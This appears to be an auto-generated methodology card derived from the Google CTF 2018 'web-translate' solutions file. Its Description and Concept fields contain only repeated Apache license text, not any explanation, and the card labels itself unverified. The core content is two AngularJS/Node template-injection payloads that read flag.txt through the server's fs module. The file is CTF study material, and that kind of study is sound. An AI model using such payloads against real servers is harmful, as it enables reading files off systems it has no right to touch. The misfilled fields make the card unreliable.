# Expected

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5F156CE9037D9BDF`
> Repository: google/google-ctf
> Original path: 2018/quals/web-translate/solutions.md
> Source: https://github.com/google/google-ctf/blob/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2018/quals/web-translate/solutions.md
> License: Apache-2.0
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** 2018
**Difficulty:** 

## Description

Copyright 2018 Google LLC Licensed under the Apache License, Version 2.0 (the "License"); you may not use this file except in compliance with the License. You may obtain a copy of the License at https://www.apache.org/licenses/LICENSE-2.0 Unless required by applicable law or agreed to in writing, software distributed under the License is distributed on an "AS IS" BASIS, WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied. See the License for the specific language governing permissions and limitations under the License.

## Concept

Copyright 2018 Google LLC Licensed under the Apache License, Version 2.0 (the "License"); you may not use this file except in compliance with the License. You may obtain a copy of the License at https://www.apache.org/licenses/LICENSE-2.0 Unless required by applicable law or agreed to in writing, software distributed under the License is distributed on an "AS IS" BASIS, WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied. See the License for the specific language governing permissions and limitations under the License.

## Objective

Reproduce the documented solution for Expected and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Obsolete payloads

## Tools

file

## Phases

### analysis: Obsolete payloads

rjamet (disabled by removing the require proxy, that was lame): epuig (disabled by wrapping AngularJS in vm2, that was too generic):

**Expected:** {{window.angular.element(window.document.body).injector().get('safeRequire')('fs').readFileSync('./flag.txt')}}
...
{{''.constructor.constructor('return b=new Buffer(100),process.binding("fs").read(process.binding("fs").open("flag.txt", 0, 0755), b, 0, 100),b+""')()}}

## Source

- Repository: `google/google-ctf`
- Path: `2018/quals/web-translate/solutions.md`
- Commit: `3aae686bc6fc976304c7d50b9c3b6b6ada3613a7`
- URL: https://github.com/google/google-ctf/blob/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2018/quals/web-translate/solutions.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
